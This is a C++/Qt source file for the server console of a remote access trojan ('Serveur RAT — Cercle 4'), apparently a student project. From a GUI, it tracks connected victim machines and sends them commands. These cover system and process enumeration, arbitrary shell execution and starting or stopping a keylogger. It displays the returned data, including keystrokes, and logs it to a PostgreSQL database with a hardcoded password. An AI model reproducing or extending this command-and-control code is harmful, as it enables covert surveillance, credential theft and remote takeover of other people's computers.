#include "MainWindow.hpp"
#include "AnalysisDialog.hpp"

#include <QVBoxLayout>
#include <QHBoxLayout>
#include <QSplitter>
#include <QGroupBox>
#include <QCloseEvent>
#include <QMessageBox>
#include <QListWidgetItem>
#include <QDateTime>
#include <QStatusBar>
#include <QDebug>

#include "LPTF_Database/LPTF_Database.hpp"

#include <iostream>

// ── Constructeur ─────────────────────────────────────────────────────────────
MainWindow::MainWindow(int port, QWidget* parent)
    : QMainWindow(parent)
    , _clientList(nullptr)
    , _commandSelector(nullptr)
    , _shellInput(nullptr)
    , _sendButton(nullptr)
    , _disconnectButton(nullptr)
    , _responseDisplay(nullptr)
    , _historyDisplay(nullptr)
    , _statusLabel(nullptr)
    , _running(false)
    , _port(port)
    , _nextClientId(1)
    , _selectedClientId(-1)
{
    setWindowTitle("Serveur RAT — Cercle 4");
    setMinimumSize(900, 600);

    setupUi();
    setupConnections();
    initDatabase();
    loadClientsFromDb();
    startServer();
}

// ── Destructeur ──────────────────────────────────────────────────────────────
MainWindow::~MainWindow()
{
    stopServer();
}

// ── setupUi() ────────────────────────────────────────────────────────────────
void MainWindow::setupUi()
{
    QWidget* central = new QWidget(this);
    setCentralWidget(central);

    QGroupBox* clientGroup = new QGroupBox("Clients connectés", this);
    QVBoxLayout* clientLayout = new QVBoxLayout(clientGroup);

    _clientList = new QListWidget(this);
    _clientList->setMinimumWidth(220);

    _disconnectButton = new QPushButton("Déconnecter le client", this);
    _disconnectButton->setEnabled(false);

    _analyzeButton = new QPushButton("Analyser la réponse", this);
    _analyzeButton->setEnabled(false); 

    clientLayout->addWidget(_clientList);
    clientLayout->addWidget(_disconnectButton);

    

    QGroupBox* commandGroup = new QGroupBox("Commandes", this);
    QVBoxLayout* commandLayout = new QVBoxLayout(commandGroup);

    QHBoxLayout* selectorLayout = new QHBoxLayout();
    QLabel* cmdLabel = new QLabel("Commande :", this);
    _commandSelector = new QComboBox(this);
    _commandSelector->addItem("Infos système",     QVariant(static_cast<int>(PacketType::GET_SYSINFO)));
    _commandSelector->addItem("Liste processus",   QVariant(static_cast<int>(PacketType::GET_PROCESSES)));
    _commandSelector->addItem("Exécuter commande", QVariant(static_cast<int>(PacketType::EXEC_CMD)));
    _commandSelector->addItem("Démarrer keylog",   QVariant(static_cast<int>(PacketType::START_KEYLOG)));
    _commandSelector->addItem("Stopper keylog",    QVariant(static_cast<int>(PacketType::STOP_KEYLOG)));

    selectorLayout->addWidget(cmdLabel);
    selectorLayout->addWidget(_commandSelector);

    QHBoxLayout* shellLayout = new QHBoxLayout();
    QLabel* shellLabel = new QLabel("Shell :", this);
    _shellInput = new QLineEdit(this);
    _shellInput->setPlaceholderText("ex: ls -la  (seulement pour EXEC_CMD)");
    _shellInput->setEnabled(false);

    shellLayout->addWidget(shellLabel);
    shellLayout->addWidget(_shellInput);

    _sendButton = new QPushButton("Envoyer la commande", this);
    _sendButton->setEnabled(false);

    commandLayout->addLayout(selectorLayout);
    commandLayout->addLayout(shellLayout);
    commandLayout->addWidget(_sendButton);

    commandLayout->addWidget(_analyzeButton);

    QGroupBox* responseGroup = new QGroupBox("Réponse", this);
    QVBoxLayout* responseLayout = new QVBoxLayout(responseGroup);

    _responseDisplay = new QTextEdit(this);
    _responseDisplay->setReadOnly(true);
    _responseDisplay->setMinimumHeight(150);

    responseLayout->addWidget(_responseDisplay);

    QGroupBox* historyGroup = new QGroupBox("Historique", this);
    QVBoxLayout* historyLayout = new QVBoxLayout(historyGroup);

    _historyDisplay = new QTextEdit(this);
    _historyDisplay->setReadOnly(true);
    _historyDisplay->setMinimumHeight(100);

    historyLayout->addWidget(_historyDisplay);

    QVBoxLayout* rightLayout = new QVBoxLayout();
    rightLayout->addWidget(commandGroup);
    rightLayout->addWidget(responseGroup);
    rightLayout->addWidget(historyGroup);

    QHBoxLayout* mainLayout = new QHBoxLayout(central);
    mainLayout->addWidget(clientGroup, 1);

    QWidget* rightPanel = new QWidget(this);
    rightPanel->setLayout(rightLayout);
    mainLayout->addWidget(rightPanel, 3);

    _statusLabel = new QLabel("Démarrage du serveur...", this);
    statusBar()->addWidget(_statusLabel);
}

// ── setupConnections() ───────────────────────────────────────────────────────
void MainWindow::setupConnections()
{
    connect(this, &MainWindow::clientConnected,
            this, &MainWindow::onClientConnected,
            Qt::QueuedConnection);

    connect(this, &MainWindow::clientDisconnected,
            this, &MainWindow::onClientDisconnected,
            Qt::QueuedConnection);

    connect(this, &MainWindow::responseReceived,
            this, &MainWindow::onResponseReceived,
            Qt::QueuedConnection);

    connect(_sendButton, &QPushButton::clicked,
            this, &MainWindow::onSendCommandClicked);

    connect(_disconnectButton, &QPushButton::clicked,
            this, &MainWindow::onDisconnectClientClicked);

    connect(_clientList, &QListWidget::itemClicked,
        this, [this](QListWidgetItem* item) {
            if (!item) return;
            _selectedClientId = item->data(Qt::UserRole).toInt();
            if (_selectedClientId == -1) {
                _sendButton->setEnabled(false);
                _disconnectButton->setEnabled(false);
                _statusLabel->setText("Client hors ligne");
                return;
            }
            _sendButton->setEnabled(true);
            _disconnectButton->setEnabled(true);
            _statusLabel->setText("Client sélectionné : "
                                  + QString::number(_selectedClientId));
            qDebug() << "Item clicked, clientId:" << _selectedClientId;
        });

    connect(_commandSelector, &QComboBox::currentIndexChanged,
            this, [this](int index) {
                PacketType type = static_cast<PacketType>(
                    _commandSelector->itemData(index).toInt());
                _shellInput->setEnabled(type == PacketType::EXEC_CMD);
            });

    connect(_analyzeButton, &QPushButton::clicked,        
            this, &MainWindow::onAnalyzeClicked);
}

// ── initDatabase() ───────────────────────────────────────────────────────────

void MainWindow::initDatabase()
{
    std::string connStr = "host=localhost port=5432 "
                          "dbname=lptf_db "
                          "user=lptf_user "
                          "password=0000";

    if (_db.connect(connStr)) {
        _db.initializeSchema();
        _db.setAllClientsOffline();
        _statusLabel->setText("Base de données connectée");
    } else {
        _statusLabel->setText("Erreur : base de données non connectée");
    }
}

// ── loadClientsFromDb() ──────────────────────────────────────────────────────

void MainWindow::loadClientsFromDb()
{
    std::vector<ClientRecord> records = _db.loadAllClients();

    for (const auto& record : records) {
        QString label = QString::fromStdString(record.hostname)
                      + "  —  "
                      + QString::fromStdString(record.ip)
                      + "  ["
                      + QString::fromStdString(record.last_seen)
                      + "]";

        QListWidgetItem* item = new QListWidgetItem(label, _clientList);
        item->setData(Qt::UserRole, -1);

        if (!record.is_online)
            item->setForeground(Qt::gray);
    }
}

// ── startServer() ────────────────────────────────────────────────────────────
void MainWindow::startServer()
{
    _server.setCallback([this](SOCKET clientSocket,
                                const std::vector<uint8_t>& data) {
        if (data.empty()) {
            // Клієнт відключився
            int clientId = -1;
            for (auto& pair : _clients) {
                if (pair.second.socket == clientSocket) {
                    clientId = pair.first;
                    break;
                }
            }
            if (clientId != -1)
                emit clientDisconnected(clientId);
            return;
        }
        onPacketReceived(clientSocket, data);
    });

    if (!_server.init(_port)) {
        _statusLabel->setText("Erreur : impossible de démarrer sur le port "
                              + QString::number(_port));
        return;
    }

    _running = true;

    _serverThread = std::thread([this]() {
        _server.run();
    });

    _statusLabel->setText("Serveur actif sur le port "
                          + QString::number(_port));
}

// ── stopServer() ─────────────────────────────────────────────────────────────
void MainWindow::stopServer()
{
    _running = false;
    _server.stop();

    if (_serverThread.joinable())
        _serverThread.join();
}

// ── onPacketReceived() ───────────────────────────────────────────────────────
void MainWindow::onPacketReceived(SOCKET clientSocket,
                                   const std::vector<uint8_t>& data)
{
    bool isNewClient = true;
    int  clientId    = -1;

    for (auto& pair : _clients) {
        if (pair.second.socket == clientSocket) {
            isNewClient = false;
            clientId    = pair.first;
            break;
        }
    }

    if (isNewClient) {
        clientId = _nextClientId++;

        ClientInfo info;
        info.socket = clientSocket;
        info.id     = clientId;
        info.dbId   = -1; // ЗМІНА 3: ініціалізуємо dbId

        sockaddr_in addr;
        int addrLen = sizeof(addr);
        getpeername(clientSocket,
                    reinterpret_cast<sockaddr*>(&addr),
                    &addrLen);
        char ipStr[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &addr.sin_addr, ipStr, sizeof(ipStr));
        info.ip = std::string(ipStr);

        _clients[clientId] = info;

        emit clientConnected(clientId, QString::fromStdString(info.ip));
    }

    LPTF_Packet packet;
    if (!packet.deserialize(data))
        return;


    switch (packet.getType()) {
        case PacketType::PING:
            return;

        case PacketType::RES_SYSINFO:
            emit responseReceived(clientId,
                                  "SYSINFO",
                                  QString::fromStdString(packet.getPayloadStr()));
            break;

        case PacketType::RES_PROCESSES:
            emit responseReceived(clientId,
                                  "PROCESSES",
                                  QString::fromStdString(packet.getPayloadStr()));
            break;

        case PacketType::RES_CMD:
            emit responseReceived(clientId,
                                  "CMD",
                                  QString::fromStdString(packet.getPayloadStr()));
            break;

        case PacketType::RES_KEYLOG:
            emit responseReceived(clientId,
                                  "KEYLOG",
                                  QString::fromStdString(packet.getPayloadStr()));
            break;

        default:
            emit responseReceived(clientId,
                                  "INCONNU",
                                  QString::fromStdString(packet.getPayloadStr()));
            break;
    }
}

// ── onClientConnected() ──────────────────────────────────────────────────────

void MainWindow::onClientConnected(int clientId, const QString& ip)
{
    //Sauvegarder le client dans la base de données
    int dbId = _db.upsertClient(ip.toStdString(), "Unknown", "Unknown");

    // Зберегти dbId у ClientInfo
    if (_clients.count(clientId))
        _clients[clientId].dbId = dbId;

    // Verifier si le client est déjà dans la liste
    bool found = false;
    for (int i = 0; i < _clientList->count(); i++) {
        QListWidgetItem* item = _clientList->item(i);
        if (item->text().contains(ip)) {
            item->setText("Client " + QString::number(clientId)
                         + "  —  " + ip + "  [EN LIGNE]");
            item->setForeground(Qt::green);
            item->setData(Qt::UserRole, clientId);
            found = true;
            break;
        }
    }

    if (!found) {
        QString label = "Client " + QString::number(clientId)
                      + "  —  " + ip + "  [EN LIGNE]";
        QListWidgetItem* item = new QListWidgetItem(label, _clientList);
        item->setData(Qt::UserRole, clientId);
        item->setForeground(Qt::green);
    }

    _statusLabel->setText("Nouveau client connecté : " + ip);
}

// ── onClientDisconnected() ───────────────────────────────────────────────────
void MainWindow::onClientDisconnected(int clientId)
{
    // Зберегти офлайн статус у базі
    if (_clients.count(clientId)) {
        int dbId = _clients[clientId].dbId;
        if (dbId > 0)
            _db.setClientOffline(dbId);
    }

    // Montrer le client comme hors ligne dans la liste
    for (int i = 0; i < _clientList->count(); i++) {
        QListWidgetItem* item = _clientList->item(i);
        if (item->data(Qt::UserRole).toInt() == clientId) {
            QString ip = _clients.count(clientId)
                       ? QString::fromStdString(_clients[clientId].ip)
                       : "?";
            item->setText("Client " + QString::number(clientId)
                         + "  —  " + ip + "  [HORS LIGNE]");
            item->setForeground(Qt::gray);
            item->setData(Qt::UserRole, -1);
            break;
        }
    }

    _clients.erase(clientId);

    if (_selectedClientId == clientId) {
        _selectedClientId = -1;
        _sendButton->setEnabled(false);
        _disconnectButton->setEnabled(false);
        _responseDisplay->clear();
    }

    _statusLabel->setText("Client " + QString::number(clientId)
                          + " déconnecté");
}

// ── onResponseReceived() ─────────────────────────────────────────────────────

void MainWindow::onResponseReceived(int clientId, const QString& type,
                                     const QString& response)
{
    // Sauvegarder la réponse dans la base de données si le client est connu
    if (_clients.count(clientId)) {
        int dbId = _clients[clientId].dbId;
        if (dbId > 0)
            _db.saveLog(dbId, type.toStdString(), response.toStdString());
    }

    // Mettre à jour le GUI
    _responseDisplay->setText(response);
    _analyzeButton->setEnabled(true);

    QString timestamp = QDateTime::currentDateTime().toString("[hh:mm:ss]");
    _historyDisplay->append(timestamp
                            + " Client " + QString::number(clientId)
                            + " [" + type + "]\n"
                            + response + "\n");
}

// ── onClientSelectionChanged() ───────────────────────────────────────────────
void MainWindow::onClientSelectionChanged()
{
    QListWidgetItem* item = _clientList->currentItem();
    if (!item) {
        _selectedClientId = -1;
        _sendButton->setEnabled(false);
        _disconnectButton->setEnabled(false);
        return;
    }

    _selectedClientId = item->data(Qt::UserRole).toInt();


    if (_selectedClientId == -1) {
        _sendButton->setEnabled(false);
        _disconnectButton->setEnabled(false);
        _statusLabel->setText("Client hors ligne — impossible d'envoyer des commandes");
        return;
    }

    _sendButton->setEnabled(true);
    _disconnectButton->setEnabled(true);

    _statusLabel->setText("Client sélectionné : "
                          + QString::number(_selectedClientId));
}

// ── onSendCommandClicked() ───────────────────────────────────────────────────
// 

void MainWindow::onSendCommandClicked()
{
    qDebug() << "selectedClientId:" << _selectedClientId;
    qDebug() << "clients count:" << (int)_clients.size();

    if (_selectedClientId == -1) {
        _statusLabel->setText("Aucun client sélectionné");
        return;
    }

    SOCKET clientSocket = getSelectedSocket();
    qDebug() << "socket valid:" << (clientSocket != INVALID_SOCKET);

    if (clientSocket == INVALID_SOCKET) {
        _statusLabel->setText("Socket invalide!");
        return;
    }

    PacketType type = static_cast<PacketType>(
        _commandSelector->currentData().toInt());

    LPTF_Packet packet;
    packet.setStatus(PacketStatus::REQUEST);
    packet.setType(type);

    if (type == PacketType::EXEC_CMD) {
        std::string cmd = _shellInput->text().toStdString();
        if (cmd.empty()) {
            _statusLabel->setText("Entrez une commande shell");
            return;
        }
        packet.setPayload(cmd);
    }

    _server.sendRaw(clientSocket, packet.serialize());
    _statusLabel->setText("Commande envoyée au client "
                          + QString::number(_selectedClientId));
}

// ── onDisconnectClientClicked() ──────────────────────────────────────────────
void MainWindow::onDisconnectClientClicked()
{
    if (_selectedClientId == -1)
        return;

    SOCKET clientSocket = getSelectedSocket();
    if (clientSocket == INVALID_SOCKET)
        return;

    _server.disconnectClient(clientSocket);
    emit clientDisconnected(_selectedClientId);
}

// ── getSelectedSocket() ──────────────────────────────────────────────────────
SOCKET MainWindow::getSelectedSocket() const
{
    auto it = _clients.find(_selectedClientId);
    if (it == _clients.end())
        return INVALID_SOCKET;
    return it->second.socket;
}

void MainWindow::onAnalyzeClicked()
{

    std::string text = _responseDisplay->toPlainText().toStdString();

    if (text.empty()) {
        _statusLabel->setText("Aucune réponse à analyser");
        return;
    }


    AnalysisDialog dialog(text, this);
    dialog.exec();
}

// ── closeEvent() ─────────────────────────────────────────────────────────────
void MainWindow::closeEvent(QCloseEvent* event)
{
    stopServer();
    event->accept();
}